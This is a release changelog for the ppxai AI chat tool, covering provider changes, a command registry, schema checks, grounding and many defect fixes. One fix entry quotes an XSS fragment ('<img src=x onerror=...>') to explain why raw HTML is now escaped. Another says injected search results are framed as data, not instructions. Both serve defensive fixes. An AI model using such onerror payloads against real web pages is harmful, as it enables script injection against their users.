- **OpenRouter is tested.** The 36-test benchmark ran against the OpenRouter API for the first time (2026-10-03): `qwen/qwen3.8-27b` (median 90.1; 96.9 on 2026-10-11 with reasoning effort low, see Fixed) and `qwen/qwen3.7-flash` (median 81.2), three runs each, in a same-day run with `gpt-5.6-terra`, `gpt-6-luna`, `gpt-5.4-mini` and `gpt-6-sol`. Native tool calling works over OpenRouter's Chat Completions endpoint with no code changes. `docs/provider-setup.md`'s OpenRouter section now shows the tested configuration (its old example listed retired models such as `google/gemini-pro-1.5`), and `docs/model-selection-guide.md` carries the full table and its caveats. The example config's `openrouter` provider defaults to `qwen/qwen3.8-27b` (1M context, $0.425/$2.55 per MTok on 2026-10-08) and routes with `extra_body.provider` `data_collection: "deny"` + `require_parameters: true`; `frequency_penalty` is gone from its `generation_params` because under `require_parameters` it excluded every `qwen3.7-flash` endpoint. (It briefly defaulted to `qwen/qwen3.8-27b:free`, which OpenRouter withdrew by 2026-10-08.)
- **Benchmark re-run, 2026-10-11, after the `respects_tool_failure` fix.** The same six models, three runs each, with hints: `gpt-5.6-terra` 96.0, `gpt-6-luna` 90.1, `gpt-5.4-mini` 87.8, `qwen/qwen3.7-flash` 80.2, `gpt-6-sol` 78.2, and `qwen/qwen3.8-27b` 83.8 without reasoning effort, 96.9 with it. `docs/model-selection-guide.md` has the tables. ADR 0016 (load provider SDKs on demand) is written and accepted for v1.19.5.

### Changed

- The shipped example config (`ppxai-config.example.json`, which seeds new installs) now lists web search backends Gemini first: `tools.web_search.order` = `gemini`, `perplexity`, `duckduckgo`. It still pinned Perplexity first after the built-in default moved to Gemini first on 2026-09-27, so a fresh install tried Perplexity before Gemini. An existing config is not changed. A test now keeps the example's order equal to the built-in default.

## [1.19.3] - 2026-09-28

Released from `bugfix/v1.19.3`, merged to master and tagged. Nine fixes, a turn-level tool strip in the web and VSCode transcripts, a refreshed deployment example, and ADR 0007's one-command-registry work (`CommandSpec` as the single source of truth for completion/`/help`/the roster, `GET /commands`, and a run of same-day follow-ups). Two of the fixes make an existing silent degradation VISIBLE, without changing what the send path does or changing a resolved fact value. Two close out the 2026-09-27 Sonar chat-completions retirement on the web_search tool's own code path. Two correct `/doctor` (it probed outside the TLS resolver, and its facts scan could describe a different config file than the one it named). Two are resolution and display: the shipped Qwen 27B-FP8 row now covers the in-place 3.8 upgrade, and the context-window badge stops multiplying its baseline by the tool-loop iteration count. The last is a web/VSCode transcript defect fixed alongside the turn-level tool strip below.

**Smoke tests pending:** the VSCode manual smoke checklist (real extension host) and the Rich/Textual smoke runs have not been run for this release; see Known limitations in `docs/release-notes-v1.19.3.md`.

### Added — one command registry (ADR 0007), landed and Accepted 2026-09-21

`CommandSpec` is now the only place a command is declared; completion, `/help`, and both JS clients' command menus all derive from it instead of restating it by hand. See [docs/decisions/0007-completion-first-class-service.md](docs/decisions/0007-completion-first-class-service.md).

- **`GET /commands?client=<id>`** serves the full roster. Both JS clients fetch it at startup and route on the entry's `dispatch` field; the hand-written `ppxai/web/shared/commands.js` and `vscode-extension/src/shared/commands.ts` are deleted outright, along with five more hand-written command lists across the tree (a Rich welcome-screen catalog that had drifted 18 commands out of date, among them).
- **⚠️ User-visible, web/VSCode: `/quit` no longer exists as a command.** Ending a client session is a UI workflow, not a slash command — web's header button is now labelled **"Leave"** (stops the local server / closes the tab; returns to login in a hosted session), and VSCode uses its existing connect/disconnect commands. `/quit` and `/exit` still work in the Rich and Textual TUIs.
- **Both JS clients fail CLOSED on slash commands when the roster can't be fetched** — e.g. web assets from a newer build talking to an older server that doesn't yet serve `GET /commands` the same way. Commands refuse with a clear error rather than silently doing nothing or guessing at a name. Web assets are served from `~/.ppxai/web`.
- **`/token set <value>` no longer risks leaking the secret to the server.** `/token` is declared `client_handled` (state lives in the browser's `localStorage` / VSCode `SecretStorage`, not on the server), so a typed-inline `/token set <bearer>` is intercepted and masked before it ever reaches the roster-dispatch path that would otherwise POST it to `/command/token`.
- **Step-5 follow-ups, same day:** `/q` is now a registered alias of `/quit` (works in Rich too, not just Textual); `/help <cmd>` renders a "Subcommands" section for commands that declare them; `/tools help` and `/tools help editing` now work in Rich, Textual and web (previously VSCode-only); VSCode's `/tools`, `/context`, `/ls`, `/tree` and (see below) `/checkpoint` output is now server-rendered via `POST /command/<name>` (format differs slightly from the old client-side rendering; `/ls "dir with spaces"` takes only the first token, matching web's existing behaviour). `/context clear` no longer leaves a stale Ctx% badge in web/VSCode; three stale `/tools agent` hints (removed by ADR 0011) are fixed.
- **⚠️ User-visible: `/checkpoint clear` asks first, in all four clients.** `/checkpoint clear` irreversibly deletes every file-backend checkpoint; VSCode's modal used to be the only confirmation any client had, so web, Rich and Textual cleared at once. With no flag it now returns a quick-pick list — Cancel first (default-highlighted), the destructive row second — so a bare Enter can never destroy anything; Cancel re-dispatches `clear --no` (deletes nothing), the second row re-dispatches `clear --yes` (clears). Scripted use needs `--yes` directly. **Both TUIs consume `CommandResult.side_effects` for the first time** (Rich: a numbered list, Enter/`0`/non-numeric/Ctrl-C all cancel; Textual: a `QuickPickDialog` modal, Escape dismisses), which also fixes two previously dead-ended prompts: `/show @<term>` with several matches now shows the pick and opens the chosen file instead of just printing a count, and `/edit <missing-file>` now offers to create it instead of just saying "not found". VSCode's legacy intercept mechanism (`LEGACY_INTERCEPTS`, `LEGACY_HANDLERS`, the router's legacy branch, `handlers/commands.ts`, `handlers/types.ts`) is deleted outright — `/checkpoint` was its last row. VSIX size: 136 KB.

### Added — VSCode AppState types are generated; a connect-time schema check (2026-09-21, later the same day)

Closes ADR 0007's open owner decision 5. `interface AppStateFields` in `vscode-extension/src/appState.ts` was hand-written and had silently drifted from `ppxai/engine/app_state_schema.json`: the schema declared 22 fields, the interface 20 — `lastMessageRole` (v1.18.0) and `modelSupportsVision` (v1.18.6) were never added, so no VSCode code could read either by name, while the web client has gated its attach-button badge on `modelSupportsVision` since v1.18.6.

- **`vscode-extension/scripts/sync-schema.js` now also emits `src/appState.generated.ts`.** The hand-written interface is deleted; the generated file is tracked and byte-stable, pinned by `tests/test_app_state_generated_types.py` (regenerated in memory on every test run, fails on any difference). Adding a field to the schema can no longer leave the VSCode type behind.
- **New, user-visible: VSCode checks the connected server's AppState shape on every (re)connect.** `vscode-extension/src/schemaGuard.ts` fetches `GET /schema/app-state` and compares it with the extension's bundled schema. A matched pair is silent. **A newer server's extra fields are adopted for the connection silently** (logged once, never a toast) — the state is stored, not rendered, since rendering code ships compiled into the extension. **A field the extension was compiled against going missing, or changing type, on the server produces exactly one visible warning**, naming the fields and both versions. An older server with no `/schema/app-state` endpoint (pre-v1.17.4) changes nothing — one log line, chat keeps working; state must not fail closed the way the command roster does, because `AppState` is constructed before any server exists. VSIX 138 KB.

Not built at the time: a VSCode-side use of the now-typed `modelSupportsVision` (web already gates its attach badge on it) and a web-side equivalent of the connect-time check (a tab survives a server restart without a page reload, but only `GET /state` is re-fetched on that path, never the schema) — both filed as open owner decisions in [docs/plan-adr-0007-completion-service.md](docs/plan-adr-0007-completion-service.md). **Both landed later the same day — see below.**

### Added — VSCode vision badge parity, web schema-drift check, schema versioning (2026-09-21, later the same day)

Three more of ADR 0007's open owner decisions closed the same day, plus one dev-facing test-isolation fix found while closing them.

- **VSCode's attach-button vision badge now updates immediately on a command-palette provider or model switch.** The premise behind "VSCode has no vision-badge behaviour" (above) was wrong — the webview has had its own untyped mirror (`activeModelSupportsVision` in `media/webview/main.js`) since v1.18.6, so the missing generated TS type never cost it the feature. What WAS broken: `chatPanel.ts::_reanchorFromServer` updated only the extension-host `AppState` and never told the webview, so its badge stayed stale until the next chat turn; and `ppxai.switchProvider`/`ppxai.switchModel` refreshed only `/status`, which doesn't carry `model_supports_vision`. Both are fixed — the re-anchor now `postMessage`s the change to the webview, and a new `reanchorState()` is called from both palette commands, mirroring web's existing `handleProviderChange`/`handleModelChange`. The attach-time image warning's wording is also corrected: it no longer promises the image "will be sent as a text placeholder" (retracted from web back in v1.19.0/Item 24) — it now says a vision sidecar or the shell tool may handle it, or the send is blocked; never silently dropped or described from a placeholder. The gate decision itself lives in a new pure module, `vscode-extension/media/webview/visionGate.js`, unit-testable under plain Node.
- **Web now re-verifies the AppState schema when a tab reconnects.** `PpxaiApp._reanchorFromServer()` gained an opt-in schema check, run only at a reconnect boundary (heartbeat recovery, tab regaining visibility) — never on first load or a plain provider/model switch. It fetches `GET /schema/app-state` and classifies it with a new pure module, `ppxai/web/shared/app-state-schema-diff.js`, a JS re-implementation of VSCode's `schemaGuard.ts` classifier held to identical verdicts by a cross-language parity test. A matching schema is silent; a newer server's extra fields are adopted quietly; **a field this tab expected going missing or changing shape on the server shows one chat notice** ("The server changed while this tab was open … reload the page to get the matching UI."); an unreachable schema endpoint logs once and blocks nothing.
- **The AppState schema's `"version"` field is now maintained**, starting at `"1.1"` (`"1.0"` sat unchanged across five earlier field-adding commits and is treated as an unmeasured historical marker, not a real signal). MAJOR bumps for a field removed/renamed/retyped, MINOR for a field added or its default changed — enforced against a new append-only `ppxai/engine/app_state_schema_history.json`, not just documented. Neither the VSCode nor the web schema check treats `version` as the verdict; both still decide on the actual fields and report `version` only as context.
- **SchemaGuard's diagnostic log now goes to the extension's existing "ppxai HTTP" output channel** instead of only the Extension Host console, which most users never open.
- **(Developer-facing) The test suite can no longer write into the developer's real `~/.ppxai`.** Found while auditing the checkpoint-clear confirmation work: the suite had been leaving ~100 empty checkpoint directories per run (measured cumulative total on one host: ~14,900, all but two empty), appending to the `/cost` usage-events sink, interleaving into real debug logs, and — despite an existing in-process guard — a spawned `ppxai-server` smoke-test subprocess was still rewriting the real TUI session-restore pointer, because that guard only ever covered the pytest process itself. Fixed by pointing `HOME` at a throwaway directory before the first `ppxai` import, which is the one point at which redirecting `HOME` actually works. Separately, a session that never checkpoints no longer leaves an empty `sessions/checkpoints/<session>/` directory behind at all — the directory is now created lazily, on the first real snapshot.

### Groundwork (not yet a supported feature) — `ppxai-server` unix-socket announce (ADR 0013 phase 1)

A prerequisite for the SSH remote backend, shipped ahead of it and not announced in the release notes: the remote-side half that a hub on another machine will drive over SSH. Nothing in ppxai uses these flags yet, the hub is not built, and ADR 0013 is still in progress, so the flags and the registry contract may change. Without the flags, the server behaves exactly as before. POSIX only; Windows refuses these flags with a message.

- **`--uds [PATH]`** serves on a unix socket instead of TCP: 0600, in a 0700 directory, set before the first connection is accepted. The server binds the socket itself and hands uvicorn the descriptor, because uvicorn's own `uds=` makes it 0666. PATH defaults to `$XDG_RUNTIME_DIR/ppxai/<id>.sock`, else `~/.ppxai/run/sock/<id>.sock`.
- **`--announce`** generates a per-launch bearer token, so auth is on even though every request arrives over the socket, including `/health`. It writes a registry entry to `~/.ppxai/run/servers/<id>.json` (0600, atomic) and prints it as JSON. The entry records the serving process's own pid (a PyInstaller launcher's pid is not the server's), disables the 5-minute idle shutdown, and is removed with the socket when the server exits. The entry format is the one versioned cross-host wire in ADR 0013: `contract: 1`, its field set pinned by `tests/fixtures/server_registry_contract_1.json`.
- **`--detach`** double-forks; the launcher prints the entry once the server has written it and exits.
- **`--list [--json]`** prints the live servers, meaning pid alive and `/health` answering with the entry's token, and deletes dead entries.

### Changed — ⚠️ grounding searches first, for every provider (ADR 0014)
Web search is its own layer, `ppxai/engine/search/` (Perplexity, Gemini and DuckDuckGo backends plus the resolver, importing nothing from the chat providers; pinned by `tests/test_search_layer_imports_no_providers.py`). The `web_search` tool is now an adapter over it, with unchanged output. Grounding on the one-off tier uses it:

- **`execution.run.grounding: true` now means `"retrieve"`.** `/v1/oneshot` and the tool-free `/v1/agent/run` search **once, with the prompt as the query** (capped at 2,000 characters), through the same backend chain as `web_search` (by default Gemini, then Perplexity, then DuckDuckGo), then call the model with the result framed ahead of the prompt as reference material. Any provider can be grounded, not only Gemini. The response's existing optional `grounding` record is set (`searched`, `queries`, `backend`, `search_cost`); the search cost is logged under the oneshot tier; the backend's hosts must pass `execution.egress_ceiling`, and a malformed ceiling is a pre-start 400. A search that finds no usable backend or fails answers without it, with `searched: false`.
- **Default web_search chain is now Gemini → Perplexity → DuckDuckGo** (was Perplexity first; owner decision 2026-09-27). Only usable backends are tried, so without `GEMINI_API_KEY` it stays Perplexity → DuckDuckGo. Set `tools.web_search.order: ["perplexity", "gemini", "duckduckgo"]` to keep the old order. Grounding uses the same chain.
- **⚠️ Upgrade: an operator who set `true` and serves Gemini** sees search move from Gemini's in-call Google Search to the resolved backend. `"native"` keeps the old behaviour. An unrecognised value is treated as off, and `/doctor` names it.
- **New optional request field on `/v1/oneshot`: `grounding: true | false | null`.** `null` or absent uses the server setting; `false` disables every kind of web search for that request (retrieval, native, the search loop); `true` is a 400 when the server cannot ground the request. The response shape is unchanged. Send `false` for untrusted or confidential prompts: retrieval sends the prompt text to a third-party search host. A server older than this ignores the field, so a caller relying on it checks the server version from `GET /health`.
- **`/doctor`** shows the grounding mode, the `retrieve` path per model, the search backend and host a prompt would reach, and the untrusted-input warning.

### Changed
- **Gemini's default model is now `gemini-3.8-flash`** (owner decision 2026-09-27). It is the newest generally available Gemini Flash model and costs half as much as `gemini-3.5-flash` through 2026-12-31: $0.75 / $3.75 per 1M input/output tokens, then $1.50 / $7.50 from 2027-01-01 (Google's price list, checked 2026-09-27). Its capabilities were measured 2026-09-13: native function calling, two parallel calls per turn, vision, 1M context and 65K output. Its tier, S, is inherited from the 3.5 line and not benchmarked. The switch covers all six places the default is written: `ppxai-config.json`, `ppxai-config.example.json`, `install.sh`, `scripts/install.ps1`, VSCode's built-in `config.ts`, and `/doctor`'s `RECOMMENDED_DEFAULTS`. `gemini-3.5-flash` stays listed. An existing config keeps its own default. Two shipped prices were wrong and are corrected in the same places: `gemini-3.5-flash` was $0.50 / $3.00 and is $1.50 / $9.00, and `gemini-3.1-flash-lite` was $0.10 / $0.40 and is $0.25 / $1.50. Session cost estimates on those models were under-reported before this.
- **The shipped config's web_search Gemini backend no longer names a model that retires on 2026-10-16.** `tools.web_search.gemini_model` in `ppxai-config.json` still said `gemini-2.5-flash`. Debt Item 54 moved the code default to `gemini-3.6-flash`, but this config value overrides that default, so web_search's Gemini backend would have failed on the sunset date for anyone running from the shipped config. It is now `gemini-3.6-flash`, the model the code default and the example config already use.
- **New installs no longer offer Perplexity models that die with the 2026-09-27 retirement.** `install.sh` and `scripts/install.ps1` stop writing `sonar-pro` and `sonar-reasoning-pro` model entries into a generated config. The VSCode extension's built-in Perplexity model list drops `sonar`, `sonar-pro`, `sonar-reasoning` and `sonar-reasoning-pro`, all chat-completions only, keeping `perplexity/sonar`. `.env.example` stops recommending `sonar-pro`. The `ppxai/__init__.py` usage example sets `perplexity/sonar`. Pricing rows stay, so older sessions still cost correctly. An existing config naming a retired id is unchanged; `/doctor` already flags it. History (benchmarks, docs, deprecation and facts tables) is left as written.
- **Tool calls collapse into one strip per assistant turn.** The transcript already grouped tools, but the engine emits one group per tool-loop *iteration* and an agentic run is usually one or two tools per iteration — so a twelve-iteration run stacked twelve collapsed strips between the prompt and the answer, each inserted above the assistant message and pushing the answer further down. There is now a level above that: one `tool-turn` row per turn, labelled with running counts (`14 tools · 8 steps ✓`), holding every iteration group. Collapsed by default; expanding it shows the steps, and expanding a step shows its tool bubbles. `/auto`'s per-iteration `━━━ Iteration n/m ━━━` system message folds into the same row instead of competing with it, and still appears on its own when a run uses no tools. Ported to the VSCode webview in the same change, since the two transcripts are line-for-line twins.
- **Tool bubbles are keyboard-operable and announce their state.** The disclosure headers were mouse-only, and there was no `aria-expanded` anywhere in the web app; they are now `role="button"`, tab-reachable, toggled with Enter or Space, and carry `aria-expanded` plus `aria-controls`.
- **The shipped microk8s coder template (`deploy/examples/microk8s/server-config.yaml`) is now v1.19.3-shaped.** It predated ADR 0010 and ADR 0012: no `execution` block, no `network.ssl`, and tool capability still declared per provider (`capabilities.native_tool_calling` / `tool_calling.mode`) — keys v1.19.1 silently ignores. Every model now carries a complete facts block; `execution.{run,collect,task,default_subagent}` and `network.ssl` are shown explicitly; Perplexity moves to the Responses-wire ids (`perplexity/sonar` plus the two gateway models) ahead of the 09-27 retirement, `tools.web_search.perplexity_model` included. Because the template enables the task tier with a default `web_search` grant, it now also shows the matching posture rather than the open default: `execution.task.sandbox.enforcement=in_process` with `/workspace` as the readable root and the standard deny list, and `execution.egress_ceiling=[api.perplexity.ai]` — the only host that grant needs. Both are deployment decisions an operator should make deliberately, so the template makes them visible. The `vllm-qwen36` entry is renamed `vllm-qwen38` with the 3.8 model id, matching the deployed ConfigMap. Example only — nothing in an existing install changes.

### Removed — ⚠️ Perplexity as a chat provider (ADR 0015)
- **Perplexity is no longer a chat provider; Gemini is the default** (owner decision 2026-09-27). Its chat-completions API retired on 2026-09-27. Perplexity stays a web search and grounding backend (`PERPLEXITY_API_KEY`, `tools.web_search`), second in the default order after Gemini. The phase-1 deprecation (warn on select) is replaced by the removal in the same release and never ships.
  - **Gone:** `PerplexityProvider` and the models it served through a Perplexity key (`openai/*`, `anthropic/*`, `google/*`, `xai/*`, and `perplexity/*` as chat); the Perplexity chat system prompt; its `AGENTS.md` hints; its model-deprecation and recommended-model rows; `ProviderName.PERPLEXITY`; `scripts/probe-perplexity-capabilities.py`. `perplexity_facts.py` keeps only the search backend's Responses-wire row. `CODING_MODEL` names `gemini-3.8-flash`.
  - **A config that still names Perplexity is ignored, loudly.** A `providers.perplexity` block is filtered out where every provider lookup goes (`config/providers.py::_get_providers`), never rewritten, and logged once at start-up. `set_provider("perplexity")` returns False and never raises, and never reaches the generic OpenAI-compatible fallback, which would have called the retired endpoint and failed every turn. The engine starts on the next configured provider. `/provider perplexity`, `/v1/oneshot` and the task tier answer with the fix; `/doctor` reports a leftover default or block with a replacement per listed model (`metadata.removed_chat_providers`).
  - **Sessions recorded on Perplexity** keep their history, continue on the current provider, and say so once (restore result `notice`; INFO event with `metadata.notice = "provider_removed"`).
  - **Defaults.** `default_provider` is `gemini` in both shipped configs, the installers' generated configs, and VSCode's built-in config and `ppxai.defaultProvider` setting; the fallback is `gemini`, then the first configured provider. `get_provider_config()` returns `{}` for an unknown provider instead of Perplexity's block.
- **Fixed with it: the shipped config's web search model was on the retired wire.** `ppxai-config.json` set `tools.web_search.perplexity_model` to bare `sonar`, which only the retired chat-completions endpoint served, so every Perplexity search and grounding call from the shipped config failed from 2026-09-27. It is now `perplexity/sonar`, as the example config already had. `/doctor` now flags any `perplexity_model` that resolves to that wire.

### Fixed
- **Perplexity web-search cost is the cost Perplexity reports.** `web_search` and grounding call Perplexity's Agent (Responses) API with `perplexity/sonar` and a `web_search` tool. Per docs.perplexity.ai (checked 2026-09-28), that costs $0.25 in and $2.50 out per 1M tokens, plus $0.0025 per `web_search` call. The shipped configs priced it at 1 / 1 per 1M, the retired Sonar chat price, and counted tokens only, so neither the tool fee nor cache writes were recorded. Each response carries `usage.cost.total_cost` (one live search: $0.00408 in total, of which $0.0025 is the tool fee and $0.00117 is cache creation), and ppxai now records that figure. The per-token config price, now 0.25 / 2.5, is only the fallback for a response without one. **Check your own `tools.web_search.pricing.perplexity`**: an installed config keeps whatever it had.
- **A hung provider call no longer keeps `ppxai-server` running after a stop.** Found on WSL: NVIDIA `kimi-k3` accepted a request and never answered. The server then ignored SIGTERM until SIGKILL, and Ctrl+C behaved the same on every platform. Three causes: uvicorn's graceful-shutdown wait had no limit; our signal handler never ran while the server was up, because uvicorn installs its own; and provider calls run in worker threads that Python waits for at exit. A stop now waits at most `server.shutdown_grace_s` (new, default 10) for in-flight requests, then as long again for provider calls, logs what it abandons, and exits. The announced server still removes its registry entry and socket first. A second SIGINT or SIGTERM forces the stop at once and cancels in-flight requests. New optional per-provider `timeout_s` bounds each call through the OpenAI SDK; unset, the SDK's 600 s read timeout with 2 retries stays. A run left `running` by a SIGKILL is still marked `interrupted` the next time the run registry loads, as before. **The packaged `ppxai-server` now obeys `kill <pid>`.** Its PyInstaller spec had `bootloader_ignore_signals=True`, unlike the other three binaries, so on Linux and macOS SIGTERM to the visible launcher process did nothing. A systemd stop did nothing either, and a SIGKILL left the server running on its port. Signals are now forwarded to the server. A terminal's Ctrl+C can then arrive twice, once via the process group and once via the launcher, so a repeat within 0.5 s counts as the same stop, not a force. **A forced stop now runs the app's own shutdown.** uvicorn skips it on a force, so sessions went unsaved, preview backends kept running, and the "stopped" line never printed; ppxai now runs that shutdown anyway, within the grace. A request cancelled at shutdown now gets **503** with `Retry-After`, instead of 500, so a caller can tell a retryable stop from a server bug. It logs one warning line instead of a `CancelledError` traceback that read like a crash, and a stop logs no ERROR lines at all: uvicorn's grace-timeout notice is a warning now. **The restart sweep runs at server start and skips other servers' runs.** Runs a previous server left `running` used to show as `running` or `cancelling` until the first `/v1` call built the registry; now they show as `interrupted` as soon as the server is up. Run metadata gains an additive `server_pid` field. The sweep leaves alone any run whose `server_pid` belongs to another live process, so starting a second server that shares `~/.ppxai/runs` (the desktop app next to the VSCode server, or several announced servers) no longer interrupts the first one's live runs. Metadata written before this change has no owner and is swept as before. `scripts/gateway-smoke.py` also revokes the bearer it mints, which it used to leave in `tokens.json` after every run. It now mints with a one-hour TTL as a backstop.
- **Grounded answers now use the search results, and cite them resolvably.** A live retest found `gemini-3.8-flash` answering from its training data against the injected results ("Contrary to sources reporting Python 3.14.7 [1], the latest stable release is ... 3.13", 3 runs of 3). The results were framed only as "may be incomplete or wrong". They now carry today's date and say they are newer than the model's training data, so current facts come from them; they stay data, not instructions. 3 runs of 3 then answered 3.14.7 with `[1]`. The `grounding` response record also gains `sources` (`[{url, title}]`, retrieval path only), so a caller can resolve `[n]`. Gemini's citation URLs are opaque Google redirects, so each source now carries Gemini's title (the domain) in the record, in the grounded prompt and in the `web_search` tool's output.
- **Gemini thinking tokens are counted as output.** Gemini reports thinking tokens apart from `candidates_token_count` but bills them as output; `_parse_usage` ignored them, so `completion_tokens` and every Gemini cost left out most of the output of a thinking model (measured: completion 55 against total 1262 on a 190-token prompt). They are now folded into `completion_tokens`, as OpenAI's field already includes its reasoning tokens, and prompt + completion equals total.
- **Gemini grounded searches were logged at 1/1000 of their cost.** `tools.web_search.pricing.gemini_grounding.per_query` is a per-query price (the shipped configs say "$35/1000 queries = $0.035 per query"), but the cost function divided it by 1000 as if it were a per-thousand price. Since v1.13.0 every Gemini grounded search was logged at $0.000035 instead of $0.035, so `/cost` under-reported Gemini web search and grounding. Found in a live retest of retrieval grounding. An operator who had compensated by writing a per-thousand value into `per_query` now needs to divide it by 1000.
- **`/cost` now counts plain `/v1/oneshot` calls and tool-free `/v1/agent/run` runs.** ADR 0008 made `/cost` sum a cross-tier usage log, but only the chat path, `/task` runs and the oneshot search-loop path wrote to it. A plain oneshot call, which is ppxai-sre's classifier traffic, recorded nothing, so every one was missing from `/cost`. The model call's own tokens are now logged under the oneshot tier, priced by the requested model id; a grounded call also logs its search (see ADR 0014 above). The wire is unchanged, and an accounting failure never fails the request.
- **No module reads config at import any more, and `@tree` honours the configured size limit.** `ppxai/engine/context.py` kept a module-level `MAX_FILE_SIZE = _get_max_injection_size()` "for backwards compatibility" when v1.13.9 made the limit configurable. It was the only import-time config read in the package, and it is what loaded the store before `initialize()` on a fresh HOME. `@tree` truncated against it, so its limit ignored config reloads. The constant is gone and `@tree` reads the same live property file injection uses. The new `tests/test_no_config_read_at_import.py` imports every `ppxai` module in a fresh process and fails on any module-level config read, with a planted read proving the probe detects one. **Removed:** the module attribute `ppxai.engine.context.MAX_FILE_SIZE`; use `ContextInjector().MAX_FILE_SIZE`.
- **Five defects from the 2026-09-26 VSCode smoke run.**
  - **`/context clear` removed nothing (defect 5, since v1.13.9).** Its removal regex expected a block the injector has never written: `**\`@x\`**` straight after `---`, where the real output is an `**Attached context:**` header and then one block per source. The command reported "Cleared N" and every injected byte stayed in history. The old tests fed the same imitation format, which is how it stayed green. It now removes the whole injected section (the tail of the message), including content that has its own ``` fences. New tests use the real `ContextInjector` output.
  - **Six VSCode webview elements started visible (defect 1).** The webview CSP allows no inline styles, so their `style="display:none"` was ignored: "⏹ Streaming..." while idle, "⚙ idle", "🤖 0 agents", the hints badge, the workspace row and a raw "Choose Files" input. They start hidden via the `hidden` attribute and toggle `el.hidden`; the CSP is unchanged.
  - **Raw HTML in message text was rendered as markup (defect 2), in VSCode and web.** marked passes HTML through, so "Use '/auto <task>'" lost `<task>`, and `<img src=x onerror=...>` in model or command output became a live element. Both clients now escape every raw-HTML token. VSCode keeps the one link shape its own renderer injects for a backticked URL.
  - **VSCode's `/auto` ran every iteration after the model said it was done (defect 6).** It looked for `TASK_COMPLETE:` only in streamed chunks, and a tool-using turn delivers its text whole in the `done` event. Both are read now (`vscode-extension/src/autoLoop.ts`). "Max iterations reached" is posted only when the loop really ran out, not after a completion or an error.
  - **VSCode never re-checked the schema after a server restart (defect 7).** The check ran only at initial connect. Window focus is VSCode's reconnect boundary, like web's tab-visible, so the focus re-anchor now runs the schema guard before re-fetching state. Provider and model switches do not, as on web.
- **`/auto` with a whitespace-only task went to the model.** The `/chat` route's task gate stripped the message before testing for the `/auto ` prefix, so `/auto    ` became bare `/auto`, missed the gate, and was sent to the provider as a chat message instead of getting the "I need a bit more detail" reply. The gate now strips only leading whitespace. Found 2026-09-27 when the test that claimed to cover it was run against a fake provider and the call showed up.
- **Every Gemini provider built its own CA-loaded TLS contexts.** google-genai builds separate async and websocket contexts from certifi unless it is handed one, even when given an `httpx_client`. Under the OpenSSL 3.0 that Windows CPython ships, each costs about 0.75s of CPU, so every Gemini client took about 1.5s and every server start about 2s. The provider now passes the SDK the cached `tls_verify()` value, and the URL fetcher, the preview proxy and its readiness poll, and the multimodal OpenAI client use it too. A CA bundle replaced in place at the same path is picked up on restart, not live.
- **`ppxai.common.file_type` called `mimetypes.init()` at import.** Nothing in that module uses `mimetypes`. On Windows each `init()` re-reads the registry (about 0.15s), and it also discards any `add_type()` registered before it, so whether `/attach`'s `.webp`/`.md` registrations survived depended on import order. The call is removed.
- **(Developer-facing) Tests can no longer reach the network.** `pytest_configure` loads `~/.ppxai/.env`, so tests that drove a real provider path made real, billed calls on every run: 19 of them across Perplexity, Gemini and OpenAI, plus DuckDuckGo, and DNS lookups from the egress policy's SSRF check. `tests/conftest.py` now blocks every non-loopback resolve and connect, and fails the test at teardown with the host named. A test opts in with `@pytest.mark.network` or the run with `PPXAI_TESTS_ALLOW_NETWORK=1`. Tests that need a reply use the new `fake_providers` fixture (`tests/fake_provider.py`); `test_usage_integration.py`, which skipped wherever a key was missing and so never ran in CI, now runs everywhere. The standalone-import sweep in `test_no_new_lazy_imports.py` runs once instead of twice.
- **(Developer-facing) The suite runs in parallel by default, and its timing report shows where the time goes.** `pytest-xdist` is a dev dependency and `addopts` carries `-n auto --dist loadfile` (`-n 0` for a serial run). The Windows suite went from 45 minutes to about 3. The end-of-run report now counts fixture setup and teardown, not only the test body: 73% of the old Windows run was setup, which the call-only report could not show. It lists the slowest tests and files, works under xdist, and names any test at least twice as slow as in the previous run (`.pytest_timings/`, gitignored). LibreOffice is hidden from tests unless they are marked `@pytest.mark.libreoffice` and `PPXAI_TESTS_ALLOW_LIBREOFFICE=1` is set: an installed LibreOffice ran headless from the preview tests, up to 38s per render, and on Windows raised a "Waiting for printer connection" dialog when the default printer was an unreachable network printer.
- **(Developer-facing) The suite no longer rewrites the tracked `ppxai-config.json`.** The Item 69 pin set `PPXAI_CONFIG_FILE` to the repo file itself, and `find_writable_config_file()` treats that variable as a write target, so the server smoke test's `/debug-log` persisted into it on every run: byte-identical on POSIX, CRLF on Windows. The pin now names a copy in the throwaway home (reads are unchanged), and `pytest_sessionfinish` fails the run if the tracked file changes.
- **The first process on a fresh HOME had no providers.** With no config anywhere, `initialize()` seeds `~/.ppxai/ppxai-config.json` from the example. But importing `ppxai` already reads config at module level (`engine/context.py`'s `MAX_FILE_SIZE`), which loaded the store before the seed existed. The store kept that empty result, so every `set_provider()` in that process returned False even with API keys set, and only the second run worked. Any container that starts with an empty HOME hit this on its first process; ppxai-sre found it 2026-09-27. `initialize()` now reloads the store on the call that seeds the file and loads `.env`. Import-time constants computed before that, such as `MAX_FILE_SIZE`, still hold their pre-seed values for the rest of that first process.
- **An `EngineClient()` built before `ppxai.config.initialize()` had no providers.** Every entry point (server, Rich, Textual) calls `initialize()` first, but an embedder that did not got an empty provider table, and every `set_provider()` returned False with nothing logged. ppxai-sre's manager had never actually switched provider (found 2026-09-27). `EngineClient.__init__` now calls a new `ppxai.config.ensure_initialized()`, which runs `initialize()` only if nothing has yet. It does not re-run a completed one, because that would re-read the provider table and discard in-place changes. The first call loads `.env` from the working directory and `~/.ppxai`, seeds `~/.ppxai/ppxai-config.json` if it is missing, and creates the `~/.ppxai` subdirectories, exactly as an entry point's `initialize()` does.
- **The server ignored `default_provider`.** `SessionManager` started every engine, the default one and each `X-Session-Id` session, on `get_available_providers()[0]`: whichever provider block came first in the config file. Neither `default_provider` nor `MODEL_PROVIDER` ever reached the web client, VSCode or `/v1/oneshot`. The shipped configs list Perplexity first, so the server started on Perplexity even with `default_provider: "gemini"`; the Perplexity deprecation's live check found it on 2026-09-27. The server now starts on `get_default_provider()`. If that provider has no API key, it tries the configured providers in file order, so it starts on a working provider rather than none. The TUIs already honoured the default.
- **A tool bubble's chevron could expand to nothing.** The ▶ chevron rendered on every tool bubble, but the details pane behind it was only built when verbose tool output was on — so with verbose off, clicking a bubble toggled a class and revealed an empty box. Details are always built now and verbose means "start expanded", which is what the VSCode webview always did. A bubble with genuinely no payload renders no chevron at all.
